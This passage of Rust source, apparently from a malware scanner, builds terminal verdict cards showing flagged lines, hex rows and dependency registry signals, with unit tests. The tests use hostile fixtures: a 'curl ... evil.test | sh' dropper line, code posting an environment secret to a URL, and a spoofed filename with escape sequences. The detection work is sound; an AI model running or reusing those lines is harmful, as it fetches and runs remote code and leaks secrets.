    let text = text.split_whitespace().collect::<Vec<_>>().join(" ");
    (!text.is_empty()).then_some(text)
}

/// The place `at` in `file`, as a card shows it: a source line, or for a
/// binary a row of bytes. `None` when no context window holds the place.
fn source_line(file: &FileAnalysis, at: Anchor) -> Option<Line> {
    let (window, at) = file.context.iter().find_map(|window| {
        let data = &window.data;
        let at = match at {
            Anchor::Byte(offset) => usize::try_from(offset.checked_sub(window.loc)?).ok()?,
            Anchor::Line(line) => {
                let skip = usize::try_from(line.checked_sub(window.line?)?).ok()?;
                match skip.checked_sub(1) {
                    None => 0,
                    Some(nth) => newlines(data).nth(nth)? + 1,
                }
            }
        };
        (at < data.len()).then_some((window, at))
    })?;
    excerpt_at(&window.data, at, window.line, window.loc)
}

/// What a card shows of `data` at byte `at`.
///
/// Text, when `first` numbers the line `data` starts on: the line holding
/// `at`, its number, its text with runs of whitespace closed up and cut to
/// what a row could ever show around the match. `None` for a blank line.
///
/// Bytes otherwise: sixteen of them from `at`, as a hex dump prints a row,
/// at their offset in the file, where `data` starts at `base`.
fn excerpt_at(data: &[u8], at: usize, first: Option<u64>, base: u64) -> Option<Line> {
    /// Bytes of a line kept either side of the match: more than any row.
    const REACH: usize = 480;
    let (before, after) = data.split_at_checked(at)?;
    let Some(first) = first else {
        return (!after.is_empty()).then(|| Line {
            offset: base.checked_add(at as u64),
            text: output::card::hex_row(after),
            ..Line::default()
        });
    };
    let begin = newlines(before).last().map_or(0, |newline| newline + 1);
    let above = newlines(before).count();
    let number = first.checked_add(u64::try_from(above).ok()?)?;
    let before = before.get(begin.max(at.saturating_sub(REACH))..)?;
    let end = newlines(after).next().unwrap_or(after.len());
    let after = after.get(..end.min(REACH))?;

    // A cut the reach made is marked; the row cuts again to its own width.
    let mut text = String::new();
    if begin < at.saturating_sub(REACH) {
        text.push('\u{2026}');
    }
    let mut focus = None;
    let mut gap = false;
    let before = String::from_utf8_lossy(before);
    let after = String::from_utf8_lossy(after);
    let matched = before.chars().count();
    for (index, c) in before.chars().chain(after.chars()).enumerate() {
        if c.is_whitespace() {
            gap = true;
            continue;
        }
        if gap && !text.is_empty() {
            text.push(' ');
        }
        gap = false;
        if focus.is_none() && index >= matched {
            focus = Some(text.chars().count());
        }
        text.push(c);
    }
    if end > REACH {
        text.push('\u{2026}');
    }
    (!text.is_empty()).then(|| Line {
        number: Some(number),
        focus: focus.unwrap_or_default(),
        text,
        ..Line::default()
    })
}

/// An artifact on this machine, read on first use: what lets a card show
/// the place an answer names without analyzing the artifact. The digest the
/// answer was asked by is the digest of these bytes, so its offsets are
/// theirs.
pub(crate) struct LocalBytes<'a> {
    path: &'a Path,
    whole: OnceCell<Option<Vec<u8>>>,
    members: OnceCell<Option<cleave::ArchiveMembers>>,
}

impl<'a> LocalBytes<'a> {
    /// Largest artifact read for an excerpt; past it the place is named.
    const MAX_READ: u64 = 256 << 20;
    /// Largest artifact parsed for claimed identity on a remote card; past it
    /// identification still runs on the bytes while full extraction is skipped.
    const MAX_IDENTITY: usize = 64 << 20;

    /// The artifact at `path`. Nothing is read yet, and a path that names
    /// no file (a package scanned by its coordinate) reads as nothing.
    pub(crate) fn new(path: &'a Path) -> Self {
        Self {
            path,
            whole: OnceCell::new(),
            members: OnceCell::new(),
        }
    }

    fn readable(&self) -> bool {
        std::fs::metadata(self.path)
            .is_ok_and(|meta| meta.is_file() && meta.len() <= Self::MAX_READ)
    }

    fn bytes(&self) -> Option<&[u8]> {
        self.whole
            .get_or_init(|| {
                self.readable()
                    .then(|| std::fs::read(self.path).ok())
                    .flatten()
            })
            .as_deref()
    }

    fn archive(&self) -> Option<&cleave::ArchiveMembers> {
        self.members
            .get_or_init(|| {
                self.readable()
                    .then(|| cleave::ArchiveMembers::open(self.path).ok().flatten())
                    .flatten()
            })
            .as_ref()
    }

    /// Format and claimed identity for this artifact: detected from its bytes
    /// when readable on disk (reused by [`Self::excerpt`]), falling back to
    /// the declared extension when the path is not on disk.
    pub(crate) fn artifact_facts(&self, label: &str) -> (String, Option<String>) {
        if let Some(bytes) = self.bytes() {
            return facts_from_bytes(self.path, label, bytes);
        }
        (declared_type_for_label(label), None)
    }

    /// Size, format, and claimed identity for one archive member of this
    /// artifact, when the archive is readable on disk. Falls back to the
    /// member's declared extension when the archive cannot be opened.
    pub(crate) fn member_facts(&self, member: &str) -> (u64, String, Option<String>) {
        if let Some(data) = self
            .archive()
            .and_then(|members| members.member(member).ok().flatten())
        {
            let size = data.len() as u64;
            let (file_type, identity) = facts_from_bytes(Path::new(member), member, &data);
            return (size, file_type, identity);
        }
        (0, declared_type_for_label(member), None)
    }

    /// What is at the place `finding` names: its line, beside what that
    /// line decodes to when it is encoded, or for a binary its bytes. `None`
    /// when the answer names no place, or the place cannot be read: a member
    /// of a nested archive, a file this machine does not hold.
    pub(crate) fn excerpt(&self, finding: &crate::hopper::Finding) -> Option<Line> {
        let at = usize::try_from(finding.off?).ok()?;
        let first = finding.line.map(|_| 1);
        let mut line = match finding.file.as_deref().filter(|file| !file.is_empty()) {
            None => excerpt_at(self.bytes()?, at, first, 0)?,
            Some(member) => {
                let data = self.archive()?.member(member).ok().flatten()?;
                excerpt_at(&data, at, first, 0)?
            }
        };
        line.decoded = decoded_literal(&line.text).filter(|_| line.number.is_some());
        Some(line)
    }
}

/// Format and claimed identity extracted directly from `bytes` via `filefacts`,
/// matching what a local cleave analysis produces for the same file.
fn facts_from_bytes(path: &Path, label: &str, bytes: &[u8]) -> (String, Option<String>) {
    let parsed = filefacts::OpenOptions::new()
        .path(path)
        .cache(filefacts::cache::env_override().unwrap_or(false))
        .open(bytes);
    let file_type = parsed.fileid().file_type();
    let ft_label = file_type.label();
    let identity = if bytes.len() <= LocalBytes::MAX_IDENTITY && may_carry_identity(file_type) {
        let mut id = parsed.identity().clone();
        // Mirror cleave's PE FileDescription promotion so OpenHash cards and
        // local cards report the same title for the same PE.
        if id.title.is_none()
            && let Some(desc) = id
                .description
                .as_ref()
                .filter(|c| c.source == "pe.version.description")
        {
            id.title = Some(desc.clone());
        }
        artifact_identity_summary((!id.is_empty()).then_some(&id), ft_label, label)
    } else {
        artifact_identity_summary(None, ft_label, label)
    };
    (display_file_type(ft_label).into_owned(), identity)
}

/// Format inferred from a label's extension alone, when no bytes are on disk;
/// empty for package coordinates, URLs, and unrecognized names.
fn declared_type_for_label(label: &str) -> String {
    if label.contains("://") || fletch::purl::Purl::parse(label).is_ok() {
        return String::new();
    }
    let declared = filefacts::fileid::declared_file_type(Path::new(label));
    display_file_type(declared.label()).into_owned()
}

/// Where each newline of `data` sits.
fn newlines(data: &[u8]) -> impl Iterator<Item = usize> + '_ {
    data.iter()
        .enumerate()
        .filter(|(_, byte)| **byte == b'\n')
        .map(|(at, _)| at)
}

/// The terminal result card for the artifact whose own files are `files`
/// (the first is its root): what it is, what it is judged to be and why,
/// its digest, its strongest rules beneath the lines they matched, and
/// `dependencies`, the cards of what it fetched, nested under it.
pub(super) fn terminal_card(
    files: &[&FileAnalysis],
    head: &CardHead<'_>,
    members: &MemberEvals,
    dependencies: Vec<Card>,
) -> String {
    let root = files.first().copied();
    let verdict = head.decision.class;
    // The filters are built from reviews: a file they hold bad is labelled.
    let labelled_bad = head.bloom_mark.is_some_and(BloomMark::is_known_bad);
    let mut card = Card::new(
        Verdict::of_with_default(
            head.decision,
            head.review,
            head.settled,
            labelled_bad,
            head.default_fpr,
        ),
        head.label,
    );
    card.file_type = root
        .map(|root| display_file_type(&root.file_type).into_owned())
        .unwrap_or_default();
    card.identity = root
        .and_then(|root| terminal_identity_summary(root, head.label))
        .unwrap_or_default();
    head.sha256.clone_into(&mut card.sha256);
    card.size = root.map_or(0, |root| root.size);
    card.notes.extend(head.provenance.registry.clone());
    if let Some(drift) = head.drift {
        let mut note = drift_note(drift);
        if let Some(reason) = drift.reason.as_deref()
            && head.said() != Some(reason)
        {
            note.push_str(" \u{00b7} ");
            note.push_str(reason);
        }
        card.notes.push(note);
    }
    if labelled_bad && verdict == Classification::Benign {
        card.notes.push("labelled malware".to_owned());
    }

    // A verdict OpenHash lowered to benign keeps only a hostile rule: the one
    // thing that still argues with the line above it.
    let overruled = head.overruled();
    let floor = if overruled {
        Criticality::Hostile
    } else {
        Criticality::Suspicious
    };
    card.evidence = evidence(files, floor);
    // A verdict a member reached with no rule to show for it still says
    // which member: somewhere to look.
    if !card.has_traits()
        && head.own < verdict
        && let Some(root) = root
    {
        card.evidence = files
            .iter()
            .filter(|file| {
                members
                    .get(&u64::from(file.id))
                    .is_some_and(|member| member.classification >= verdict)
            })
            .map(|file| evidence_path(root, &file.path))
            .filter(|path| !path.is_empty())
            .take(MAX_FLAGGED)
            .map(|path| Evidence {
                path,
                traits: Vec::new(),
            })
            .collect();
    }

    // What this run fetched leads; what OpenHash cites follows, unless this
    // run already shows it.
    // Only what no rule here produces is cited: nothing of it has a place.
    // A member OpenHash names only by its digest was unpacked here: its path
    // is in this analysis.
    let citations: Vec<crate::hopper::Finding> = head
        .citations
        .iter()
        .cloned()
        .map(|mut finding| {
            let unnamed = crate::remote::reference_kind(&finding.id).is_some()
                && finding.file.as_deref().is_none_or(str::is_empty);
            let held = root
                .zip(finding.digest())
                .filter(|_| unnamed)
                .and_then(|(root, digest)| {
                    let file = files
                        .iter()
                        .skip(1)
                        .find(|f| f.sha256.eq_ignore_ascii_case(digest))?;
                    Some(evidence_path(root, &file.path)).filter(|path| !path.is_empty())
                });
            if held.is_some() {
                finding.file = held;
            }
            finding
        })
        .collect();
    card.cite(&citations, &|_| None, head.known);
    for nested in &mut card.nested {
        if let Some(file) = files.iter().find(|file| {
            !nested.sha256.is_empty() && file.sha256.eq_ignore_ascii_case(&nested.sha256)
        }) {
            nested.size = file.size;
            if nested.file_type.is_empty() {
                nested.file_type = display_file_type(&file.file_type).into_owned();
            }
            if nested.identity.is_empty()
                && let Some(identity) = terminal_identity_summary(file, &nested.name)
            {
                nested.identity = identity;
            }
        }
    }
    let cited = std::mem::replace(&mut card.nested, dependencies);
    for reference in cited {
        if !card
            .nested
            .iter()
            .any(|nested| nested.name == reference.name)
        {
            card.nested.push(reference);
        }
    }
    if head.bloom_mark == Some(BloomMark::Sighted) {
        card.verdict.feeds.get_or_insert(0);
    }
    let unlisted = card.nested.len().saturating_sub(MAX_NESTED);
    card.nested.truncate(MAX_NESTED);

    let said = head.said();
    // OpenHash's sentence comes with no grade, so beside a rule shown here it
    // could as easily argue with the verdict as explain it: the rule leads.
    // Where OpenHash lowered the verdict, its sentence is why, and an
    // interpretation made here is of the analysis OpenHash overruled.
    let ungraded = head.interpretation.is_none()
        && card.has_traits()
        && head.settled != Some(Settled::Lowered);
    let said = if overruled {
        head.openhash_reason
    } else {
        said.filter(|_| !ungraded)
    };
    card.conclude(verdict, said, head.settled.is_some() || labelled_bad);
    match unlisted {
        0 => {}
        1 => card.trailer.push("1 more flagged dependency".to_owned()),
        n => card.trailer.push(format!("{n} more flagged dependencies")),
    }
    output::card::render(&card, output::card_width())
}

/// Collapse cleave's decoded-region path duplication. A region decoded out
/// of a member (a unicode-escape/base64 blob) is pathed as
/// `…!!MEMBER!!MEMBER##encoding@off` — the member repeats around the archive
/// delimiter. When the segment before `##` is immediately preceded by an
/// identical `!!MEMBER`, drop the duplicate so it reads as
/// `MEMBER##encoding@off`. A no-op for any other path.
fn collapse_decoded_dup(path: &str) -> Cow<'_, str> {
    let Some((head, tail)) = path.rsplit_once(ENCODING_DELIMITER) else {
        return Cow::Borrowed(path);
    };
    // The last archive segment before the encoding marker, and everything before
    // it. If that preceding text ends with an identical `!!<segment>`, the member
    // is doubled — keep one copy.
    let Some((rest, seg)) = head.rsplit_once(ARCHIVE_DELIMITER) else {
        return Cow::Borrowed(path);
    };
    if !seg.is_empty()
        && (rest == seg
            || rest
                .strip_suffix(seg)
                .is_some_and(|before| before.ends_with(ARCHIVE_DELIMITER)))
    {
        return Cow::Owned(format!("{rest}{ENCODING_DELIMITER}{tail}"));
    }
    Cow::Borrowed(path)
}

/// How a dependency's card sorts among its siblings.
#[derive(Clone, Copy)]
enum Standing {
    /// The model graded the fetched bytes.
    Graded(Decision),
    /// The bytes landed, but the model could not grade them.
    Ungraded,
    /// No bytes landed; the registry record itself flags the package.
    Registry,
}

/// The cards of what a scan fetched, to nest under the artifact that asked
/// for it: one for each dependency worth a look — graded suspicious or
/// hostile, or carrying a suspicious finding however it graded — and for
/// each package whose registry record flags it (pulled, or held for
/// security) though no bytes landed. Worst first; fetch order among equals.
///
/// Nothing is said of the dependencies that stayed quiet. Their count says
/// nothing at the decision point, and a section that ends by naming what it
/// declined to show reads as withheld evidence rather than a clean pass.
pub(super) fn dependency_cards(
    fetched: Fetched<'_>,
    report: &cleave::AnalysisReport,
    index: &ReportIndex<'_>,
    cleared: bool,
) -> Vec<Card> {
    let mut cards: Vec<(Standing, Card)> = Vec::new();

    for subject in fetched_subjects(fetched, index) {
        // A severe static finding remains an issue even when the model grades
        // these bytes benign. Merely notable dependencies stay out of this view,
        // and under a card a review `cleared` so does a verdict nothing severe
        // backs: the ruling answered for what the artifact declares.
        let verdict = subject.verdict();
        if !subject.has_finding(index, Criticality::Suspicious)
            && (cleared || !verdict.is_some_and(|v| v.class >= Classification::Suspicious))
        {
            continue;
        }
        let rec = subject.edge;
        let view: Vec<&FileAnalysis> = report
            .files
            .iter()
            .filter(|file| {
                subject.files.contains(&file.id)
                    || subject.registry.is_some_and(|r| r.file_id == file.id)
            })
            .collect();
        let mut card = Card::new(
            verdict.map_or_else(
                || Verdict::standing("Unrated"),
                |decision| Verdict::of(&decision, None, None, false),
            ),
            display_locator(&rec.locator),
        );
        card.relation = match rec.kind {
            filefacts::RefKind::Command => "install command",
            filefacts::RefKind::UrlFetch => "download",
            _ => "dependency",
        };
        card.identity = declared_at(rec, index);
        card.sha256 = rec.content_sha256.clone().unwrap_or_default();
        card.size = rec.size.unwrap_or_default();
        card.notes.extend(unusual_origin(rec));
        let mut signals = Vec::new();
        if matches!(rec.outcome, fletch::fetch::Outcome::PinMismatch) {
            signals.push("checksum mismatch");
        }
        match subject.registry {
            Some(registry) => card.notes.extend(registry_notes(registry, signals, false)),
            None if !signals.is_empty() => card.notes.push(signals.join(" \u{b7} ")),
            None => {}
        }
        if let Some(drift) = fetched
            .deps
            .iter()
            .find(|dep| {
                dep.locator == rec.locator
                    && rec.content_sha256.as_deref() == Some(dep.sha256.as_str())
            })
            .and_then(|dep| dep.drift.as_ref())
        {
            let mut note = drift_note(drift);
            if let Some(reason) = drift.reason.as_deref() {
                note.push_str(" \u{00b7} ");
                note.push_str(reason);
            }
            card.notes.push(note);
        }
        card.evidence = evidence(&view, Criticality::Suspicious);
        let class = verdict.map_or(Classification::Benign, |v| v.class);
        // A verdict no rule shown explains still names the member that
        // reached it, so it points somewhere a reader can look.
        if !card.has_traits()
            && class >= Classification::Suspicious
            && let Some(member) = subject.deciding_member()
            && let Some(root) = view.first()
        {
            let path = evidence_path(root, &member.path);
            if !path.is_empty() {
                card.evidence.push(Evidence {
                    path,
                    traits: Vec::new(),
                });
            }
        }
        card.conclude(class, None, false);
        cards.push((verdict.map_or(Standing::Ungraded, Standing::Graded), card));
    }

    for registry in registry_only(fetched) {
        // A registry-only entry (no bytes fetched, so no verdict) is shown only
        // when the registry itself flags it — a pulled version or a security
        // hold. "Older than fetch age limit" and other benign states are not
        // findings, and showing them would bury the ones that are.
        let record = &registry.provenance.record;
        let word = if record.security_hold == Some(true) {
            "On hold"
        } else if record.version_removed == Some(true) {
            "Removed"
        } else {
            continue;
        };
        let view: Vec<&FileAnalysis> = report
            .files
            .iter()
            .filter(|file| file.id == registry.file_id)
            .collect();
        let mut card = Card::new(Verdict::standing(word), display_locator(&registry.locator));
        card.relation = "dependency";
        card.notes = registry_notes(registry, Vec::new(), true);
        card.evidence = evidence(&view, Criticality::Suspicious);
        // Nothing was fetched, so no file of its own to show: name the file
        // that cited it, or the reader cannot tell where the reference came
        // from (a Lua `require "smb"` reads as an npm dependency of what).
        if card.evidence.is_empty()
            && let Some(sha) = fetched
                .edges
                .iter()
                .find(|edge| edge.locator == registry.locator)
                .and_then(|edge| edge.source_sha256.as_deref())
            && let Some(root) = report.files.first()
            && let Some(source) = report.files.iter().find(|file| file.sha256 == sha)
        {
            let path = evidence_path(root, &source.path);
            if !path.is_empty() {
                card.evidence.push(Evidence {
                    path,
                    traits: Vec::new(),
                });
            }
        }
        cards.push((Standing::Registry, card));
    }

    // Stable: fetch order holds among equals.
    cards.sort_by(|(a, _), (b, _)| standing_order(*a, *b));
    cards.into_iter().map(|(_, card)| card).collect()
}

/// Graded dependencies worst first, then those the model could not grade,
/// then registry-only records.
fn standing_order(a: Standing, b: Standing) -> std::cmp::Ordering {
    use Standing::{Graded, Registry, Ungraded};
    use std::cmp::Ordering::{Equal, Greater, Less};
    match (a, b) {
        (Graded(a), Graded(b)) => worst_first(&a, &b),
        (Graded(_), _) | (Ungraded, Registry) => Less,
        (_, Graded(_)) | (Registry, Ungraded) => Greater,
        (Ungraded, Ungraded) | (Registry, Registry) => Equal,
    }
}

/// A dependency's locator as a reader needs it: a PURL without the qualifiers
/// that only pick which file of the release was fetched (`checksum`,
/// `file_name` — the bytes' own hash pins those), keeping any that could swap
/// the release itself (`repository_url`, `download_url`). Anything else — a
/// URL — as it was written.
fn display_locator(locator: &str) -> String {
    fletch::purl::Purl::parse(locator)
        .map_or_else(|_| locator.to_owned(), |purl| purl.identity().to_string())
}

/// Where a dependency was declared, beside its name: the declaring file
/// and, when a context window holds the reference, its line —
/// `Dockerfile:14`, or `line 14` in the scanned file itself.
fn declared_at(rec: &FetchRecord, index: &ReportIndex<'_>) -> String {
    let Some(file) = rec
        .source_sha256
        .as_deref()
        .and_then(|sha| index.by_sha.get(sha))
    else {
        return String::new();
    };
    let line = rec
        .source_offset
        .and_then(|offset| context_line_at(file, offset));
    if file.depth == 0 {
        return line.map_or_else(String::new, |line| format!("line {line}"));
    }
    let path = terminal_finding_path(&file.path);
    line.map_or_else(|| path.clone(), |line| format!("{path}:{line}"))
}

/// Where a dependency's bytes were served from, when that is news: a resolved
/// URL, or the end of its redirects, that is not a recognized download from
/// the locator's own registry. A PyPI package served by files.pythonhosted.org
/// tells the reader nothing; one served from anywhere else is the first thing
/// to check.
fn unusual_origin(rec: &FetchRecord) -> Option<String> {
    let typ = fletch::purl::Purl::parse(&rec.locator)
        .ok()
        .map(|purl| purl.typ().to_owned());
    let expected = |url: &str| {
        url == rec.locator
            || typ.as_deref().is_some_and(|typ| {
                fletch::purl::Purl::from_url(url).is_some_and(|purl| purl.typ() == typ)
            })
    };
    let resolved = rec.resolved_url.as_deref();
    let final_url = rec
        .final_url
        .as_deref()
        .filter(|url| Some(*url) != resolved);
    // The last hop served the bytes, so it is the one to name.
    [final_url, resolved]
        .into_iter()
        .flatten()
        .find(|url| !expected(url))
        .map(|url| format!("served from {}", output::tty_text(url)))
}

/// The registry's account of a dependency as at most two notes: its
/// standing (age, downloads, maintainers) and any warning signals on one,
/// a deprecation notice on the other. `flags_in_verdict` drops the removal
/// and security-hold signals a registry-only card already names as its
/// verdict. The registry and metadata URLs behind the record stay in the
/// JSON.
fn registry_notes(
    registry: &DependencyRegistry,
    mut signals: Vec<&'static str>,
    flags_in_verdict: bool,
) -> Vec<String> {
    let record = &registry.provenance.record;
    let mut parts = Vec::new();
    if let Some(age) = record.age_days {
        parts.push(format!("{age}d old"));
    }
    if let Some(downloads) = record.downloads_recent.or(record.downloads_total) {
        parts.push(format!("{} downloads", output::with_commas(downloads)));
    }
    if let Some(maintainers) = record.maintainers {
        let noun = if maintainers == 1 {
            "maintainer"
        } else {
            "maintainers"
        };
        parts.push(format!("{maintainers} {noun}"));
    }
    if !flags_in_verdict {
        if record.version_removed == Some(true) {
            signals.push("version removed");
        }
        if record.security_hold == Some(true) {
            signals.push("security hold");
        }
    }
    if record.publisher_in_maintainers == Some(false) {
        signals.push("publisher not in maintainers");
    }
    if record.publisher_verified == Some(false) {
        signals.push("publisher unverified");
    }
    if record.has_install_script == Some(true) {
        signals.push("install script");
    }
    parts.extend(signals.into_iter().map(str::to_owned));
    let mut notes = Vec::new();
    if !parts.is_empty() {
        notes.push(parts.join(" \u{00b7} "));
    }
    // Publisher-written text; the card escapes it like every other note.
    notes.extend(
        record
            .deprecated
            .as_deref()
            .map(|notice| format!("deprecated: {notice}")),
    );
    notes
}

/// What an artifact was held against, and what was new: the exit status under
/// `--drift`, in words.
fn drift_note(drift: &crate::drift::ScanDrift) -> String {
    let said = match (drift.verdict, drift.existing_verdict) {
        (Some(Classification::Benign), Some(before)) if before > Classification::Benign => {
            format!(
                " \u{00b7} {} before too, nothing worse added",
                before.as_str()
            )
        }
        (Some(added), _) if added > Classification::Benign => {
            format!(" \u{00b7} what it added is {}", added.as_str())
        }
        _ => String::new(),
    };
    format!("drift vs {} ({}){said}", drift.previous, drift.source)
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A name from a sample keeps its hostile characters visible, escaped:
    /// an OSC 8 hyperlink and a bidi override are evidence, never dropped and
    /// never acted on.
    #[test]
    fn a_drift_note_says_what_is_new() {
        use Classification::{Benign, Hostile, Suspicious};
        let note = |verdict, existing_verdict| {
            drift_note(&crate::drift::ScanDrift {
                previous: "pkg:npm/a@1.0.0".into(),
                source: "local".into(),
                verdict: Some(verdict),
                existing_verdict: Some(existing_verdict),
                ..Default::default()
            })
        };
        let plain = "drift vs pkg:npm/a@1.0.0 (local)";
        assert_eq!(note(Benign, Benign), plain);
        assert_eq!(
            note(Benign, Hostile),
            format!("{plain} \u{b7} hostile before too, nothing worse added")
        );
        assert_eq!(
            note(Suspicious, Hostile),
            format!("{plain} \u{b7} what it added is suspicious")
        );
    }

    #[test]
    fn hostile_characters_in_a_name_are_escaped_not_dropped() {
        let name = "\x1b]8;;https://evil.test\x07setup\u{202e}gpj.exe\x1b]8;;\x07";
        let shown = terminal_safe_text(name);
        assert!(!shown.contains('\x1b') && !shown.contains('\u{202e}'));
        assert!(shown.contains("\\u{1b}]8;;https://evil.test"), "{shown}");
        assert!(shown.contains("\\u{202e}"), "{shown}");
        assert_eq!(terminal_safe_text("a\n\tb  c"), "a b c");
    }

    fn terminal_report(value: serde_json::Value) -> cleave::AnalysisReport {
        serde_json::from_value(value).expect("valid terminal report fixture")
    }

    /// What `evidence` shows for `report`: each file's path with the
    /// descriptions of the rules under it.
    fn shown(report: &cleave::AnalysisReport, floor: Criticality) -> Vec<(String, Vec<String>)> {
        let files: Vec<&FileAnalysis> = report.files.iter().collect();
        evidence(&files, floor)
            .into_iter()
            .map(|e| {
                let rules = e.traits.into_iter().map(|t| t.description).collect();
                (e.path, rules)
            })
            .collect()
    }

    /// A container's conclusion is shown under the member it drew from, the
    /// member's own rules beside it, strongest first; the copy the container
    /// inherited from that member is not a second finding.
    #[test]
    fn a_composite_is_shown_under_the_member_it_drew_from() {
        let report = terminal_report(serde_json::json!({
            "version": "3",
            "files": [
                {
                    "id": 0, "path": "sample.zip", "depth": 0,
                    "file_type": "zip", "sha256": "root", "size": 10,
                    "findings": [
                        {"id": "objectives/dropper::one", "desc": "Archive dropper", "conf": 0.99, "crit": "hostile"},
                        {"id": "objectives/member::copy", "desc": "Inherited copy", "conf": 1.0, "crit": "hostile", "src": 1}
                    ],
                    "composite_sources": {
                        "objectives/dropper::one": [{"file": 1, "line": 42}]
                    }
                },
                {
                    "id": 1, "path": "sample.zip!!nested/agent.py", "depth": 1,
                    "file_type": "python", "sha256": "member", "size": 8,
                    "findings": [
                        {"id": "objectives/member::copy", "desc": "Remote terminal agent", "conf": 0.98, "crit": "hostile"},
                        {"id": "micro-behaviors/evasion::one", "desc": "Hides execution", "conf": 0.9, "crit": "suspicious"},
                        {"id": "metadata/package::one", "desc": "Routine package metadata", "conf": 1.0, "crit": "notable"}
                    ]
                }
            ]
        }));
        assert_eq!(
            shown(&report, Criticality::Suspicious),
            [(
                "nested/agent.py".to_owned(),
                vec![
                    "Archive dropper".to_owned(),
                    "Remote terminal agent".to_owned(),
                    "Hides execution".to_owned(),
                ]
            )]
        );
        // A card OpenHash lowered keeps only what still argues with it.
        assert_eq!(
            shown(&report, Criticality::Hostile)[0].1,
            ["Archive dropper", "Remote terminal agent"]
        );
    }

    /// A card shows three rules at most, never a notable one, and counts the
    /// files whose rules it had no room for.
    #[test]
    fn a_card_shows_its_three_strongest_rules_and_counts_the_rest() {
        let rule = |family: &str, desc: &str, crit: &str| serde_json::json!({"id": format!("{family}::one"), "desc": desc, "conf": 0.9, "crit": crit});
        let member = |id: u32, name: &str, findings: serde_json::Value| {
            serde_json::json!({"id": id, "path": format!("pkg.tgz!!{name}"), "depth": 1,
                "file_type": "javascript", "sha256": name, "size": 8, "findings": findings})
        };
        let report = terminal_report(serde_json::json!({
            "version": "3",
            "files": [
                {"id": 0, "path": "pkg.tgz", "depth": 0, "file_type": "npm", "sha256": "root", "size": 10,
                 "findings": [rule("metadata/archive/layout", "Archive contains many members", "notable")]},
                member(1, "a.js", serde_json::json!([
                    rule("capabilities/network", "Contacts remote host", "suspicious"),
                    rule("metadata/identity", "Unsigned identity", "notable"),
                ])),
                member(2, "b.js", serde_json::json!([
                    rule("objectives/exfil/session", "Relays a session token", "hostile"),
                ])),
                member(3, "c.js", serde_json::json!([
                    rule("evasion/packing", "Packed executable", "suspicious"),
                ])),
                member(4, "d.js", serde_json::json!([
                    rule("objectives/persistence/cron", "Installs a cron job", "suspicious"),
                ])),
                member(5, "e.js", serde_json::json!([
                    rule("objectives/persistence/rc", "Appends to a shell profile", "suspicious"),
                ])),
            ]
        }));
        let files: Vec<&FileAnalysis> = report.files.iter().collect();
        let evidence = evidence(&files, Criticality::Suspicious);
        let paths: Vec<&str> = evidence.iter().map(|e| e.path.as_str()).collect();
        assert_eq!(paths, ["b.js", "a.js", "c.js"], "the hostile rule leads");
        assert!(
            evidence
                .iter()
                .flat_map(|e| &e.traits)
                .all(|t| t.criticality >= Criticality::Suspicious)
        );
    }

    /// A window of source at byte 100, its first line numbered 10.
    fn source() -> FileAnalysis {
        FileAnalysis {
            id: 0,
            path: "run.py".to_owned(),
            context: vec![cleave::types::ContextLine {
                loc: 100,
                line: Some(10),
                col: None,
                data: b"import os\n\nkey = os.getenv('K')\n    requests.post(url,  data=key)\n"
                    .to_vec(),
            }],
            ..FileAnalysis::default()
        }
    }

    /// A place in a file reads as the line that holds it: numbered from the
    /// window's first line, whitespace closed up, the match's column kept.
    #[test]
    fn a_place_reads_as_its_source_line() {
        let file = source();
        let at = |anchor| source_line(&file, anchor);
        assert_eq!(
            at(Anchor::Byte(120)),
            Some(Line {
                number: Some(12),
                text: "key = os.getenv('K')".to_owned(),
                focus: 9,
                ..Line::default()
            })
        );
        assert_eq!(
            at(Anchor::Line(13)),
            Some(Line {
                number: Some(13),
                text: "requests.post(url, data=key)".to_owned(),
                ..Line::default()
            })
        );
        assert_eq!(context_line_at(&file, 136), Some(13));
        // Outside every window, on a blank line, or in a window with no
        // lines (a binary): nothing to show.
        assert_eq!(at(Anchor::Byte(99)), None);
        assert_eq!(at(Anchor::Byte(400)), None);
        assert_eq!(at(Anchor::Line(9)), None);
        assert_eq!(at(Anchor::Byte(110)), None);
    }

    /// A place in a binary reads as a row of its bytes, at their offset in
    /// the file.
    #[test]
    fn a_place_in_a_binary_reads_as_a_row_of_bytes() {
        let mut binary = source();
        binary.context[0].line = None;
        binary.context[0].data = b"\x7fELF\x02\x01\x01\x00MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00tail".to_vec();
        assert_eq!(
            source_line(&binary, Anchor::Byte(108)),
            Some(Line {
                offset: Some(108),
                text: "4d5a9000 03000000 04000000 ffff0000  MZ..............".to_owned(),
                ..Line::default()
            })
        );
        // The last bytes of a window are a short row.
        assert_eq!(
            source_line(&binary, Anchor::Byte(124)).map(|line| line.text),
            Some(format!("{:<35}  tail", "7461696c"))
        );
        assert_eq!(context_line_at(&binary, 108), None, "bytes have no line");
    }

    /// An answer names a place and this machine holds the file: the place is
    /// read from disk, in the file itself or in one member of an archive,
    /// with nothing analyzed. A place that cannot be read shows nothing.
    #[test]
    fn a_place_an_answer_names_is_read_from_the_local_file() {
        let dir = tempfile::tempdir().expect("a directory");
        let script = dir.path().join("drop.sh");
        std::fs::write(&script, "#!/bin/sh\n\ncurl -s https://evil.test/x | sh\n").expect("write");
        let rule = |file: Option<&str>, off: u64, line: Option<u64>| crate::hopper::Finding {
            id: "objectives/dropper/pipe::curl-sh".to_owned(),
            crit: 5,
            file: file.map(str::to_owned),
            off: Some(off),
            line,
            ..Default::default()
        };
        let local = LocalBytes::new(&script);
        assert_eq!(
            local.excerpt(&rule(None, 19, Some(3))),
            Some(Line {
                number: Some(3),
                text: "curl -s https://evil.test/x | sh".to_owned(),
                focus: 8,
                ..Line::default()
            })
        );
        // The same place with no line is read as bytes.
        let bytes = local.excerpt(&rule(None, 0, None)).expect("a row");
        assert_eq!(bytes.offset, Some(0));
        assert!(
            bytes.text.starts_with("23212f62 696e2f73"),
            "{}",
            bytes.text
        );
        assert_eq!(
            local.excerpt(&rule(None, 4096, Some(3))),
            None,
            "past the end"
        );

        let archive = dir.path().join("pkg.tar");
        let member = b"set -e\ncurl -s https://evil.test/x | sh\n";
        let mut header = tar::Header::new_gnu();
        header.set_size(member.len() as u64);
        header.set_mode(0o644);
        header.set_cksum();
        let mut tar = tar::Builder::new(std::fs::File::create(&archive).expect("create"));
        tar.append_data(&mut header, "scripts/install.sh", &member[..])
            .expect("member");
        tar.finish().expect("finish");
        drop(tar);
        let local = LocalBytes::new(&archive);
        let member = local
